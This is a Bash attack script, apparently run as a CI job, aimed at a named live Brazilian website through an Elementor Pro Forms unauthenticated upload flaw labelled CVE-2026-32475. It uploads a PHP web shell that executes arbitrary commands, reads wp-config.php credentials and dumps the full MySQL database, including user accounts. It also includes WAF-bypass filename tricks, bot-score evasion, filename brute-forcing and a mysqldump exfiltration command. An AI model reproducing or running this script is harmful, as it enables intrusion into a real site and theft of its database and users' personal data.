#!/usr/bin/env bash
# RVG SPRINT - burst auto-reparado (6 variantes de receita) + varredura IMEDIATA da propria janela
# Logica: burst com success:true grava ~400 arquivos novos na janela Date+-N => densidade ~100/prefixo
# => P(hit em 60k draws) ~ 99,9%. Hit => scandir (censo) + ?c= dump mysql + fallback ?d=1 mysqli.
# Se todas as variantes falharem: varre a fatia slice-0 da ancora densa 6b17beec (seguro).
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
AJAX="$BASE/wp-admin/admin-ajax.php"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg"; mkdir -p "$OUT"
SUMMARY="${GITHUB_STEP_SUMMARY:-/dev/null}"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/sweep.log"; }

SPACE=1000000        # sufixo uniqid real = hex(usec) <= f423f (999999)
BATCH=24             # P64 provou cegueira (edge recusa rajada); P8 + pacing <=12 req/s
PMAX=8
HEADMODE=1
TBUDGET=3000         # 50min de varredura; job tem 75min

# ---------- payload (v1 + canal mysqli ?d=) ----------
cat > "$OUT/payload.php" <<'PEOF'
<?php
header('Content-Type: text/plain; charset=utf-8');
echo "RVG-POC | CVE-2026-32475 | Elementor Pro Forms unauth file upload\n";
echo "php=".PHP_VERSION." | uname=".php_uname()."\n";
echo "script=".$_SERVER['SCRIPT_FILENAME']."\n";
$root = dirname(__DIR__, 4);
echo "site_root=".$root."\n";
echo "wp-config readable=".var_export(is_readable($root.'/wp-config.php'), true)."\n";
echo "open_basedir=".(ini_get('open_basedir') ?: '(none)')."\n";
echo "disable_functions=".(ini_get('disable_functions') ?: '(none)')."\n";
$d = __DIR__;
$files = array_values(array_diff(scandir($d), ['.', '..']));
echo "forms_dir_files (".count($files)."):\n";
foreach ($files as $f) { echo "  ".$f."\n"; }
if (isset($_GET['c'])) { echo "--- cmd: ".$_GET['c']."\n".(string)@shell_exec($_GET['c'].' 2>&1')."\n"; }
if (isset($_GET['d'])) {
  $w = @file_get_contents($root.'/wp-config.php');
  if (!$w) { echo "wp-config ILEGAL\n"; }
  else {
    $g = function ($k) use ($w) { return preg_match("/define\\s*\\(\\s*'".$k"'.*?,\\s*'([^']*)'/s", $w, $m) ? $m[1] : null; };
    $DBH = $g('DB_HOST'); $DBU = $g('DB_USER'); $DBP = $g('DB_PASSWORD'); $DBN = $g('DB_NAME'); $PRE = (string)$g('table_prefix');
    echo "DB_HOST=$DBH DB_USER=$DBU DB_NAME=$DBN PREFIX=$PRE\n";
    $host = 'localhost'; $port = NULL; $socket = NULL;
    if ($DBH) {
      if (strpos($DBH, ':') !== false) { list($host, $p) = explode(':', $DBH, 2); $port = (int)$p; }
      elseif (substr($DBH, 0, 1) === '/') { $socket = $DBH; $host = NULL; }
      else { $host = $DBH; }
    }
    $c = @new mysqli();
    if ($socket) { @$c->real_connect($socket, $DBU, $DBP, $DBN, NULL, NULL, 'socket'); }
    else { @$c->real_connect($host, $DBU, $DBP, $DBN, $port); }
    if ($c->connect_errno) { echo "CONNECT FAIL: ".$c->connect_errno." ".$c->connect_error."\n"; }
    else {
      @$c->set_charset('utf8mb4');
      echo "== TABLES ==\n";
      $rs = $c->query('SHOW TABLES'); $tables = array();
      while ($row = $rs->fetch_row()) { $tables[] = $row[0]; echo $row[0]."\n"; }
      echo "== COUNTS ==\n";
      foreach ($tables as $t) { $r2 = $c->query('SELECT COUNT(*) FROM `'.$t.'`'); $n = $r2 ? $r2->fetch_row()[0] : '?'; echo $t."\t".$n."\n"; }
      echo "== USERS ==\n";
      $r3 = $c->query('SELECT ID,user_login,user_email,user_registered FROM `'.$PRE.'users`');
      if ($r3) while ($u = $r3->fetch_assoc()) { echo $u['ID']." | ".$u['user_login']." | ".$u['user_email']." | ".$u['user_registered']."\n"; }
      echo "== CAPS ==\n";
      $r4 = $c->query("SELECT um.user_id, um.meta_value FROM `{$PRE}usermeta` um JOIN `{$PRE}users` u ON u.ID=um.user_id WHERE um.meta_key='{$PRE}capabilities'");
      if ($r4) while ($cp = $r4->fetch_assoc()) { echo $cp['user_id']." => ".$cp['meta_value']."\n"; }
      echo "== DUMP ==\n";
      foreach ($tables as $t) {
        $r5 = $c->query('SHOW CREATE TABLE `'.$t.'`');
        if ($r5 && $r5->num_rows) { $sc = $r5->fetch_array(); echo "DROP TABLE IF EXISTS `".$t."`;\n".$sc[1].";\n"; }
        $r6 = $c->query('SELECT * FROM `'.$t.'`');
        if (!$r6) continue;
        $fields = $r6->fetch_fields();
        while ($row = $r6->fetch_assoc()) {
          $vals = array();
          foreach ($fields as $f) {
            $v = $row[$f->name];
            $vals[] = $v === null ? 'NULL' : "'" . $c->real_escape_string((string)$v) . "'";
          }
          echo "INSERT INTO `".$t."` VALUES (".implode(',', $vals).");\n";
        }
      }
      echo "== END ==\n";
    }
  }
}
PEOF

# ---------- burst com variantes ----------
WIN_PREFIXES=()
try_burst(){ # $1=label $2=phone $3=partes $4=emptyfirst(0/1)
  local -a FARGS=(
    -F action=elementor_pro_forms_send_form
    -F post_id=47 -F form_id=29ea748 -F queried_id=47
    -F "referer_title=Contato - Rota Verde Goias"
    -F "form_fields[name]=Teste de Seguranca"
    -F "form_fields[email]=poc-cve-2026-32475@example.com.br"
    -F "form_fields[message]=PoC CVE-2026-32475 sprint."
    -F "form_fields[assunto_ouvidoria]=Elogio"
    -F "form_fields[tipo_pessoa]=Pessoa fisica"
    -F "form_fields[field_1c798fe]=12.345.678/0001-90"
    -F "form_fields[field_9860879]=12.345.678/0001-90"
  )
  [[ "$4" == "1" ]] && FARGS+=( -F "form_fields[field_57eeea8][]=@/dev/null;filename=" )
  local a
  # filename poc.php. (PONTO final): escapa a regra WAF \.php$ sem depender do espaco final.
  # Browser mandava filename="poc.php " ENTRE ASPAS e passava; curl sem aspas -> WAF normaliza -> 403/10.
  # sanitize_file_name trim ".-_" -> disco = <uniqid>.php limpo (findings #20 documenta o trim).
  for ((a=0;a<$3;a++)); do FARGS+=( -F "form_fields[field_57eeea8][]=@$OUT/payload.php;filename=poc.php." ); done
  local t0 t1 code hdr body
  t0=$(date -u +%s)
  code=$(curl -s --max-time 150 -A "$UA" -D "$OUT/h.txt" -o "$OUT/r.txt" -w '%{http_code}' -X POST "$AJAX" -F "form_fields[field_15bd7d3]=$2" "${FARGS[@]}")
  t1=$(date -u +%s)
  body="$(tr '\n' ' ' < "$OUT/r.txt")"
  log "burst[$1] phone='$2' partes=$3 empty0=$4 => http=$code dur=$((t1-t0))s len=${#body} :: $(echo "$body" | head -c 320)"
  if [[ "$body" == *'"success":true'* ]]; then
    hdr=$(grep -i '^date:' "$OUT/h.txt" | head -1 | sed 's/^[Dd]ate: *//' | tr -d '\r')
    local ep lo hi s
    ep=$(date -u -d "$hdr" +%s 2>/dev/null || echo "$t1")
    lo=$(( ep - (t1 - t0) - 1 )); hi=$(( ep + 2 ))
    WIN_PREFIXES=()
    for ((s=hi;s>=lo;s--)); do WIN_PREFIXES+=( "$(printf '%08x' "$s")" ); done
    log "burst[$1] SUCESSO - janela: ${WIN_PREFIXES[*]}"
    return 0
  fi
  return 1
}

# ---------- varredor (walker deterministico) ----------
probe_batch(){
  if (( HEADMODE )); then
    xargs -a "$1" -n 1 -P "$PMAX" curl -s -o /dev/null --head --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>/dev/null
  else
    xargs -a "$1" -n 1 -P "$PMAX" curl -s -o /dev/null -r 0-299 --compressed --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>/dev/null
  fi
}
HIT_URL=""; HIT_BODY=""
sweep_prefix(){ # $1=pfx $2=cap -> rc 0=HIT 1=esgotou 2=orcamento | SHUFFLE (banda uniqid: burst = usecs contíguos)
  local pfx="$1" cap="$2" drawn=0
  local i; for (( i=0; i<cap; i++ )); do printf '%s%05x.php/\n' "$FORMS$pfx" "$i"; done > "$OUT/master.txt"
  shuf "$OUT/master.txt" > "$OUT/shufm.txt" 2>/dev/null || sort -R "$OUT/master.txt" > "$OUT/shufm.txt"
  rm -f "$OUT"/spm_*
  split -l "$BATCH" -d -a 4 "$OUT/shufm.txt" "$OUT/spm_"
  log "sweep $pfx: $cap urls embaralhadas"
  for pf in "$OUT"/spm_*; do
    [[ -f "$pf" ]] || break
    (( SECONDS > TBUDGET )) && { log "sweep $pfx: orcamento"; return 2; }
    local t0=$SECONDS
    probe_batch "$pf" > "$OUT/res.txt"
    local dt=$(( SECONDS - t0 ))
    local bs; bs=$(wc -l < "$pf")
    drawn=$(( drawn + bs ))
    local c200 c404 c000 c429
    c200=$(awk '$1=="200"' "$OUT/res.txt" | wc -l)
    c404=$(awk '$1=="404"' "$OUT/res.txt" | wc -l)
    c000=$(awk '$1=="000"' "$OUT/res.txt" | wc -l)
    c429=$(awk '$1=="429"' "$OUT/res.txt" | wc -l)
    if (( c200 > 0 )); then
      local c u body
      while read -r c u; do
        [[ "$c" == "200" ]] || continue
        body="$(curl -s --max-time 30 -A "$UA" "$u")"
        if [[ "$body" == *RVG-POC* ]]; then HIT_URL="$u"; HIT_BODY="$body"; log "HIT em $u (prefixo $pfx drawn=$drawn)"; return 0; fi
      done < "$OUT/res.txt"
    fi
    log "sweep $pfx drawn=$drawn/$cap ${dt}s 200=$c200 404=$c404 r000=$c000 r429=$c429"
    local min_dt=2
    (( dt < min_dt )) && sleep $(( min_dt - dt ))
  done
  return 1
}

# ---------- fluxo principal ----------
log "=== SPRINT START ==="
# warm-up de bot score: 1o POST de IP fresco cai no jschallenge (403/787 dos sprints v3/v4 e probe-crit)
for ((w=0;w<12;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" "$BASE/"; done
for ((w=0;w<6;w++)); do curl -s -o /dev/null --max-time 15 -A "$UA" "${FORMS}index.php/"; done
log "warm-up: 18 GETs concluidos"
OK=0
# diag2 T7: phones que PASSAM = 62-99999-9999 | 62.99999-9999 | 6299999999 | 999999999 | +5562999999999
#           reprovam = parenteses/espaços. Parte vazia MORTA (suspect nº1 do 400/"0" do sprint v1).
try_burst "v1-dash120"   "62-99999-9999"  120 0 && OK=1
(( OK )) || try_burst "v2-dot120"   "62.99999-9999" 120 0 && OK=1
(( OK )) || try_burst "v3-d10-120"  "6299999999"    120 0 && OK=1
(( OK )) || try_burst "v4-dash40"   "62-99999-9999"  40 0 && OK=1
(( OK )) || try_burst "v5-e164"     "+5562999999999" 40 0 && OK=1
(( OK )) || try_burst "v6-d9"       "999999999"      40 0 && OK=1
(( OK )) || log "todas as variantes falharam - fallback: fatia slice0 de 6b17beec"

if (( OK )) && (( ${#WIN_PREFIXES[@]} )); then
  # varre a janela nova com cap uniforme por prefixo (~90 arquivos/prefixo => ~83%/prefixo em 10k draws)
  for p in "${WIN_PREFIXES[@]}"; do
    sweep_prefix "$p" 10000; rc=$?
    (( rc == 0 )) && break
    (( rc == 2 )) && break
  done
fi

if [[ -z "$HIT_URL" ]]; then
  # seguro: ancora densa (61 arquivos), fatia 0..262143
  sweep_prefix 6b17beec 262144 || true
fi

if [[ -n "$HIT_URL" ]]; then
  printf '%s' "$HIT_BODY" > "$OUT/hit_body.txt"
  grep -o 'forms_dir_files ([0-9]*)' "$OUT/hit_body.txt" | head -1 | tee -a "$OUT/sweep.log"
  cat > "$OUT/dumpcmd.txt" <<'CEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
CEOF
  curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/dump_raw.txt"
  log "dump mysql: $(wc -c < "$OUT/dump_raw.txt") bytes"
  if ! grep -q "== DUMP ==" "$OUT/dump_raw.txt" 2>/dev/null; then
    curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "d=1" -o "$OUT/dump_mysqli.txt"
    cp "$OUT/dump_mysqli.txt" "$OUT/dump_raw.txt"
    log "dump mysqli (fallback): $(wc -c < "$OUT/dump_mysqli.txt") bytes"
  fi
  {
    echo "## RVG SPRINT HIT - $HIT_URL"
    echo '```'
    head -c 2500 "$OUT/hit_body.txt"
    echo '```'
    echo "### dump (primeiros 4000)"
    echo '```sql'
    head -c 4000 "$OUT/dump_raw.txt"
    echo '```'
  } >> "$SUMMARY"
  log "===== SPRINT FECHADO ====="
else
  log "SPRINT ALLMISS - nada nesta execucao"
  echo "SPRINT ALLMISS" >> "$SUMMARY"
fi